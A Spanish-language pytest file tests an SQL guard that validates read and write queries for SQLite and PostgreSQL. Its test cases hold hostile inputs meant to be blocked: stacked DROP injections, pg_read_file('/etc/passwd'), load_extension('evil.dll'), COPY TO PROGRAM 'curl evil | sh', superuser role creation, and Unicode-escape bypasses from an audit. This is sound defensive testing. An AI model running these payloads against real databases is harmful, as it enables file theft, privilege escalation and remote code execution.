# ==============================================================================
# SCRIPT_ID: executor_sql_guard_tests
# DESCRIPTION: Tests del SQL Guard: tokenizador (literales, identificadores,
#   comentarios, $tag$), una sola sentencia, solo lectura, PRAGMA en lista
#   blanca, funciones peligrosas, escritura con confirmacion y bypass conocidos.
# INPUTS: {}
# OUTPUTS: {"asserts": "cobertura de validate_read / validate_write"}
# DEPENDENCIES: [pytest, executor.sql_guard]
# EPSG_TARGET: n/a
# ==============================================================================

from __future__ import annotations

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[3]))

from atlasgeo_ai.executor.sql_guard import (  # noqa: E402
    SQLConfirmationRequired,
    SQLGuardError,
    SQLInjectionError,
    validate_query,
    validate_read,
    validate_write,
)

BOTH = ["sqlite", "postgres"]


# ----------------------------------------------------------------- lectura OK

@pytest.mark.parametrize("dialect", BOTH)
@pytest.mark.parametrize("sql", [
    "SELECT * FROM x WHERE id = 1",
    "select id, nombre from items;",
    "  SELECT 1 ;  ;",
    "SELECT 'a;b' AS v",                                   # ; dentro de literal NO bloquea
    "SELECT 'drop table x' AS v",                          # palabra peligrosa en literal
    "SELECT \"drop\" FROM t",                              # identificador entrecomillado
    "SELECT 'it''s; fine' FROM t",
    "SELECT * FROM t WHERE a = 'x' -- comentario; DROP TABLE t",
    "SELECT /* DROP TABLE x; */ 1",
    "WITH a AS (SELECT 1 AS n) SELECT * FROM a",
    "WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r WHERE n<5) SELECT n FROM r",
    "SELECT replace(nombre, 'a', 'b') FROM t",
    "SELECT * FROM \"Red Vial\" WHERE \"order\" > 1",
    "SELECT * FROM x WHERE n = 'Ñandú; ＤＲＯＰ'",
    "VALUES (1), (2)",
])
def test_lectura_valida(sql, dialect):
    out = validate_read(sql, dialect)
    assert out and not out.rstrip().endswith(";")


def test_normaliza_sin_comentarios_ni_punto_y_coma():
    assert validate_read("SELECT 1 -- hola\n;", "sqlite") == "SELECT 1"
    out = validate_read("SELECT 'a;b' /* c */ ;", "postgres")
    assert out.startswith("SELECT 'a;b'") and "/*" not in out and not out.endswith(";")


def test_pg_parametros_y_dollar_quote():
    assert validate_read("SELECT * FROM x WHERE id=$1", "postgres")
    assert validate_read("SELECT $q$ ; DROP TABLE x $q$", "postgres")
    assert validate_read("SELECT E'it\\'s; ok'", "postgres")
    assert validate_read("SELECT current_setting('search_path')", "postgres")
    assert validate_read("SELECT pg_sleep(1)", "postgres")


# ---------------------------------------------------------- lectura rechazada

@pytest.mark.parametrize("dialect", BOTH)
@pytest.mark.parametrize("sql", [
    "",
    "   ",
    "-- solo comentario",
    ";",
    "SELECT 1; DROP TABLE x",
    "SELECT 1;DROP TABLE x--",
    "SELECT * FROM x; DROP TABLE x--",
    "SELECT 1 /* a */; /* b */ DELETE FROM t",
    "select 1 ;\nupdate t set a=1",
    "DROP TABLE x",
    "DELETE FROM t",
    "UPDATE t SET a = 1",
    "INSERT INTO t VALUES (1)",
    "CREATE TABLE t (id int)",
    "ALTER TABLE t ADD COLUMN c int",
    "TRUNCATE t",
    "GRANT ALL ON t TO u",
    "ATTACH DATABASE 'x.db' AS x",
    "VACUUM",
    "WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d",
    "WITH i AS (INSERT INTO t VALUES (1) RETURNING *) SELECT * FROM i",
    "WITH u AS (UPDATE t SET a=1 RETURNING *) SELECT * FROM u",
    "wIiTh x AS (select 1) dElEtE from t",
    "SELECT 1) AS a; DROP TABLE t; SELECT * FROM (SELECT 1",
    "SELECT (1",
    "SELECT 1)",
    "SELECT 'sin cerrar",
    "SELECT \"sin cerrar",
    "SELECT 1 ​; DROP TABLE t",                      # caracter invisible
    "SELECT 1\x00; DROP TABLE t",
    "SELECT ＤＲＯＰ FROM t",                              # NFKC: DROP fullwidth
    "SELECT * FROM t -- \n; DROP TABLE t",
    "SELECT * FROM t /* \n */ ; DELETE FROM t",
])
def test_lectura_rechazada(sql, dialect):
    with pytest.raises(SQLGuardError):
        validate_read(sql, dialect)


@pytest.mark.parametrize("sql", [
    "SELECT load_extension('evil.dll')",
    "SELECT LOAD_EXTENSION('x', 'y')",
    "SELECT \"load_extension\"('x')",
    "SELECT 'load_extension'('x')",
    "SELECT main.load_extension ('x')",
    "SELECT readfile('/etc/passwd')",
    "SELECT writefile('a.txt', 'x')",
    "SELECT fts3_tokenizer('simple')",
    "SELECT DropGeoTable('t')",
    "select CreateSpatialIndex('t','geom')",
    "SELECT DisableSpatialIndex('t','geom')",
    "SELECT InitSpatialMetaData(1)",
    "SELECT AddGeometryColumn('t','g',4326,'POINT')",
    "SELECT RecoverGeometryColumn('t','g',4326,'POINT')",
    "SELECT CreateTopologyTables('t')",
    "SELECT ImportSHP('a','t','UTF-8')",
    "SELECT ExportSHP('t','g','a','UTF-8')",
    "SELECT ImportDXF('a')",
    "SELECT ExportKML('t','g','a')",
    "SELECT gpkgAddSpatialIndex('t','g')",
    "SELECT * FROM t WHERE a IN (SELECT load_extension('x'))",
])
def test_sqlite_funciones_peligrosas(sql):
    with pytest.raises(SQLGuardError):
        validate_read(sql, "sqlite")


@pytest.mark.parametrize("sql", [
    "SELECT pg_read_file('/etc/passwd')",
    "SELECT pg_catalog.pg_read_file('/etc/passwd')",
    "SELECT \"pg_read_file\"('/etc/passwd')",
    "SELECT PG_READ_BINARY_FILE('x')",
    "SELECT pg_ls_dir('/')",
    "SELECT lo_import('/etc/passwd')",
    "SELECT lo_export(1, '/tmp/x')",
    "SELECT dblink('host=x', 'select 1')",
    "SELECT dblink_exec('x', 'drop table t')",
    "SELECT set_config('log_statement','none',false)",
    "SELECT pg_terminate_backend(123)",
    "SELECT pg_cancel_backend(123)",
    "SELECT pg_reload_conf()",
    "SELECT pg_sleep(100)",
    "SELECT pg_sleep(1+1)",
    "SELECT pg_sleep(x) FROM t",
    "SELECT pg_sleep_for('1 hour')",
    "SELECT query_to_xml('delete from t', true, true, '')",
    "SELECT pg_advisory_lock(1)",
    "SELECT nextval('s')",
    "SELECT AddGeometryColumn('t','g',4326,'POINT',2)",
    "SELECT * INTO nueva FROM t",
    "SELECT * FROM t FOR UPDATE",
    "SELECT * FROM t FOR SHARE",
    "SELECT * FROM t FOR NO KEY UPDATE",
])
def test_postgres_funciones_y_construcciones_peligrosas(sql):
    with pytest.raises(SQLGuardError):
        validate_read(sql, "postgres")


# ------------------------------------------------------------------- PRAGMA

@pytest.mark.parametrize("sql", [
    "PRAGMA table_info(items)",
    "pragma TABLE_INFO('items')",
    "PRAGMA main.table_info(\"Red Vial\")",
    "PRAGMA table_xinfo(items)",
    "PRAGMA table_list",
    "PRAGMA index_list(items)",
    "PRAGMA index_info(idx_a)",
    "PRAGMA index_xinfo(idx_a)",
    "PRAGMA foreign_key_list(items)",
    "PRAGMA database_list",
    "PRAGMA compile_options",
    "PRAGMA function_list",
    "PRAGMA collation_list;",
])
def test_pragma_permitido(sql):
    assert validate_read(sql, "sqlite").upper().startswith("PRAGMA")


@pytest.mark.parametrize("sql", [
    "PRAGMA writable_schema = ON",
    "PRAGMA writable_schema=1",
    "PRAGMA journal_mode = DELETE",
    "PRAGMA journal_mode(WAL)",
    "PRAGMA query_only = OFF",
    "PRAGMA table_info(items) = 3",
    "PRAGMA table_info",                                   # sin argumento es valido en sintaxis, ver abajo
    "PRAGMA database_list(x)",
    "PRAGMA compile_options(1)",
    "PRAGMA trusted_schema(0)",
    "PRAGMA foreign_keys = ON",
    "PRAGMA user_version = 5",
    "PRAGMA table_info(a, b)",
    "PRAGMA table_info(a); PRAGMA writable_schema=1",
    "PRAGMA main.journal_mode",
    "PRAGMA integrity_check",
])
def test_pragma_rechazado(sql):
    if sql == "PRAGMA table_info":
        # sin argumento: SQLite devuelve vacio; es inocuo y se acepta
        assert validate_read(sql, "sqlite")
        return
    with pytest.raises(SQLGuardError):
        validate_read(sql, "sqlite")


def test_pragma_no_existe_en_postgres():
    with pytest.raises(SQLGuardError):
        validate_read("PRAGMA table_info(x)", "postgres")


# ---------------------------------------------------------------- escritura

@pytest.mark.parametrize("dialect", BOTH)
@pytest.mark.parametrize("sql", [
    "INSERT INTO t (a) VALUES (1)",
    "UPDATE t SET a = 1 WHERE id = 3",
    "CREATE TABLE t (id int)",
    "CREATE TABLE a (id int REFERENCES b ON DELETE CASCADE ON UPDATE CASCADE)",
    "CREATE INDEX i ON t (a)",
    "ALTER TABLE t ADD COLUMN c int",
    "INSERT INTO t VALUES (1) ON CONFLICT (id) DO UPDATE SET a = 2",
    "-- limpiar luego: DROP DATABASE x\nCREATE TABLE a(id int)",
    "/* DROP SCHEMA x */ UPDATE t SET a=1 WHERE id=1",
    "INSERT INTO t VALUES ('DROP TABLE x; DELETE FROM y')",
    "UPDATE t SET a = (SELECT max(b) FROM u WHERE u.id = 1) WHERE id = 2",
])
def test_escritura_valida(sql, dialect):
    assert validate_write(sql, dialect)


@pytest.mark.parametrize("dialect", BOTH)
@pytest.mark.parametrize("sql", [
    "COPY t TO PROGRAM 'curl evil | sh'",
    "COPY t FROM PROGRAM 'cat /etc/passwd'",
    "copy t from '/etc/passwd'",
    "COPY (SELECT 1) TO '/tmp/x'",
    "DO $$ BEGIN PERFORM 1; END $$",
    "do language plpgsql $$ begin end $$",
    "CREATE EXTENSION dblink",
    "create extension if not exists plpython3u",
    "ALTER EXTENSION postgis UPDATE",
    "DROP EXTENSION postgis",
    "ALTER SYSTEM SET work_mem='1GB'",
    "ALTER ROLE postgres PASSWORD 'x'",
    "ALTER USER postgres SUPERUSER",
    "CREATE ROLE evil SUPERUSER",
    "CREATE USER evil",
    "GRANT ALL ON t TO u",
    "REVOKE ALL ON t FROM u",
    "DROP DATABASE catastro",
    "drop  schema public cascade",
    "TRUNCATE a, b CASCADE",
    "TRUNCATE TABLE a CASCADE",
    "CREATE FUNCTION f() RETURNS int LANGUAGE plpython3u AS $$ return 1 $$",
    "CREATE LANGUAGE plpythonu",
    "CREATE SERVER s FOREIGN DATA WRAPPER file_fdw",
    "SET ROLE postgres",
    "SELECT load_extension('x')",
    "SELECT 1; DROP TABLE x",
    "INSERT INTO t VALUES (1); DELETE FROM t WHERE 1=1",
    "ATTACH DATABASE 'x' AS y",
    "PRAGMA writable_schema=1",
    "VACUUM INTO '/tmp/x.db'",
    "UPDATE sqlite_master SET sql='x'",
])
def test_escritura_rechazada_siempre(sql, dialect):
    with pytest.raises(SQLGuardError):
        validate_write(sql, dialect, confirm_destructive=True)   # ni con confirmacion


@pytest.mark.parametrize("sql", [
    "DROP TABLE tmp_resultados",
    "drop   table if exists t cascade",
    "TRUNCATE t",
    "TRUNCATE TABLE a, b",
    "DELETE FROM t",
    "delete from t;",
    "UPDATE t SET a = 1",
    "UPDATE t SET a = (SELECT 1 WHERE true)",              # el WHERE es del subselect
    "DELETE FROM t WHERE 1=1",
    "DELETE FROM t WHERE true",
    "WITH d AS (DELETE FROM t RETURNING *) INSERT INTO log SELECT * FROM d",
    "DELETE FROM t WHERE id = 3",                             # borrar filas SIEMPRE pide confirmacion, con o sin WHERE
    "WITH d AS (DELETE FROM t WHERE id = 3 RETURNING id) INSERT INTO log SELECT * FROM d",
    "DROP INDEX i",
    "DROP VIEW v",
    "ALTER TABLE t DROP COLUMN c",
])
def test_destructivo_exige_confirmacion(sql):
    with pytest.raises(SQLConfirmationRequired):
        validate_write(sql, "postgres")
    assert validate_write(sql, "postgres", confirm_destructive=True)


def test_confirmacion_en_sqlite():
    for sql in ("DELETE FROM t", "DELETE FROM t WHERE id = 1", "REPLACE INTO t VALUES (1)", "DROP TABLE t", "ALTER TABLE t DROP COLUMN c"):
        with pytest.raises(SQLConfirmationRequired):
            validate_write(sql, "sqlite")
        assert validate_write(sql, "sqlite", confirm_destructive=True)


def test_no_confirma_lo_que_no_borra():
    """Insertar, actualizar con WHERE, crear y las FK con ON DELETE no son destructivos."""
    for sql in ("INSERT INTO t VALUES (1)", "UPDATE t SET a = 1 WHERE id = 3", "CREATE TABLE t (id int)",
                "CREATE TABLE a (id int REFERENCES b ON DELETE CASCADE)", "ALTER TABLE t ADD COLUMN c int",
                "INSERT INTO t VALUES ('DROP TABLE x; DELETE FROM y')"):
        assert validate_write(sql, "postgres")


def test_destructive_operations_nombra_la_operacion():
    from atlasgeo_ai.executor.sql_guard import _tokenize, destructive_operations

    def ops(sql):
        return destructive_operations(_tokenize(sql, "postgres")[0])
    assert ops("DROP INDEX i") == ["DROP INDEX"] and ops("ALTER TABLE t DROP COLUMN c") == ["ALTER ... DROP COLUMN"]
    assert ops("DELETE FROM t WHERE id=1") == ["DELETE (borra filas)"] and ops("SELECT 1") == []


def test_split_statements_respeta_literales_y_comentarios():
    from atlasgeo_ai.executor.sql_guard import split_statements

    got = split_statements("CREATE TABLE a(x text); INSERT INTO a VALUES ('uno; dos'); -- fin; no\nDROP TABLE a;")
    assert got == ["CREATE TABLE a(x text)", "INSERT INTO a VALUES ('uno; dos')", "DROP TABLE a"]
    assert split_statements("") == [] and split_statements("  ;  ") == []


def test_postgres_write_rechaza_select_y_with_lectura():
    for q in ("SELECT 1", "WITH a AS (SELECT 1) SELECT * FROM a"):
        with pytest.raises(SQLGuardError):
            validate_write(q, "postgres")
    assert validate_write("WITH a AS (SELECT 1 AS n) INSERT INTO t SELECT n FROM a", "postgres")


def test_sqlite_write_permite_funciones_spatialite_de_ddl():
    assert validate_write("SELECT CreateSpatialIndex('t','geom')", "sqlite")
    assert validate_write("SELECT AddGeometryColumn('t','g',4326,'POINT','XY')", "sqlite")


def test_dialecto_invalido():
    with pytest.raises(SQLGuardError):
        validate_read("SELECT 1", "oracle")


def test_motivo_es_accionable_y_trunca_sql():
    with pytest.raises(SQLGuardError) as ei:
        validate_read("SELECT 1; " + "x" * 1000, "postgres")
    assert "una sola sentencia" in ei.value.reason.lower() or "mas de una" in ei.value.reason
    assert len(str(ei.value)) < 600


def test_compat_api_antigua():
    with pytest.raises(SQLInjectionError):
        validate_query("SELECT * FROM x; DROP TABLE x--")
    validate_query("SELECT * FROM x WHERE id=$1")


# ---- Bypass encontrados en la auditoria de seguridad (SEC-03..07, SEC-21) ----------------------------------------
@pytest.mark.parametrize("sql", [
    """SELECT U&"pg\\005Fread\\005Ffile"('/etc/passwd')""",
    """SELECT * FROM U&"pg\\005Fauthid\"""",
    "SELECT U&'\\0041' UESCAPE '!'",
    "SELECT * FROM ts_stat('SELECT pg_read_file(''/x'')::tsvector')",
    "SELECT ts_rewrite('a'::tsquery, 'SELECT 1')",
    "SELECT pg_sleep(5), pg_sleep(5)",
])
def test_lectura_postgres_bypass_cerrados(sql):
    with pytest.raises(SQLGuardError):
        validate_read(sql, "postgres")


@pytest.mark.parametrize("sql", [
    "CREATE FUNCTION f() RETURNS int LANGUAGE 'c' AS 'x', 'y'",
    'CREATE FUNCTION f() RETURNS int LANGUAGE "plpython3u" AS $$ return 1 $$',
    'SET "role" TO postgres',
    "SET session_authorization TO postgres",
    "SET default_transaction_read_only = off",
    "ALTER DATABASE gis SET default_transaction_read_only = off",
])
def test_escritura_postgres_bypass_cerrados(sql):
    with pytest.raises(SQLGuardError):
        validate_write(sql, "postgres", confirm_destructive=True)


@pytest.mark.parametrize("sql,dialect", [
    ("EXPLAIN ANALYZE DELETE FROM t", "postgres"),
    ("EXPLAIN (ANALYZE) DELETE FROM t", "postgres"),
    ("MERGE INTO t USING s ON t.id = s.id WHEN MATCHED THEN DELETE", "postgres"),
    ("UPDATE t SET a = 1 WHERE (1=1)", "postgres"),
    ("UPDATE t SET a = 1 WHERE 'x' = 'x'", "postgres"),
    ("ALTER TABLE t DISABLE ROW LEVEL SECURITY", "postgres"),
    ("INSERT OR REPLACE INTO t VALUES (1)", "sqlite"),
])
def test_operaciones_destructivas_escondidas_piden_confirmacion(sql, dialect):
    with pytest.raises(SQLConfirmationRequired):
        validate_write(sql, dialect)
    validate_write(sql, dialect, confirm_destructive=True)


def test_sqlite_export_import_de_archivos_bloqueados():
    for sql in ("SELECT ExportSHP('t','geom','C:/x','UTF-8')", "SELECT ImportSHP('C:/x','t','UTF-8')"):
        with pytest.raises(SQLGuardError):
            validate_write(sql, "sqlite")


def test_consultas_legitimas_siguen_pasando():
    validate_read("SELECT pg_sleep(1), pg_sleep(2)", "postgres")
    validate_read("SELECT u & 3 FROM t", "postgres")
    validate_read("SELECT replace(nombre, 'a', 'b') FROM t", "postgres")
    validate_write("UPDATE t SET a = 1 WHERE (id = 3)", "postgres")
    validate_write("CREATE FUNCTION f() RETURNS int LANGUAGE plpgsql AS $$ BEGIN RETURN 1; END $$", "postgres",
                   confirm_destructive=True)
    validate_read("SELECT * FROM pgr_dijkstra('SELECT id, source, target, cost FROM red', 1, 2)", "postgres")


@pytest.mark.parametrize("sql", [
    "CREATE FUNCTION f() RETURNS text LANGUAGE sql AS $$ SELECT pg_read_file('/etc/passwd') $$",
    "CREATE OR REPLACE PROCEDURE p() LANGUAGE plpgsql AS $$ BEGIN EXECUTE 'COPY t TO PROGRAM x'; END $$",
    "CREATE TRIGGER tr AFTER INSERT ON t FOR EACH ROW EXECUTE FUNCTION f()",
    "CREATE RULE r AS ON INSERT TO t DO INSTEAD NOTHING",
])
def test_codigo_que_corre_en_el_servidor_pide_confirmacion(sql):
    with pytest.raises(SQLConfirmationRequired):
        validate_write(sql, "postgres")


def test_sql_escondido_en_pgrouting_se_revisa():
    with pytest.raises(SQLGuardError, match="pgr_dijkstra"):
        validate_read("SELECT * FROM pgr_dijkstra('SELECT pg_read_file(''/x'')::int id, 1 source, 1 target, 1 cost', "
                      "1, 2)", "postgres")
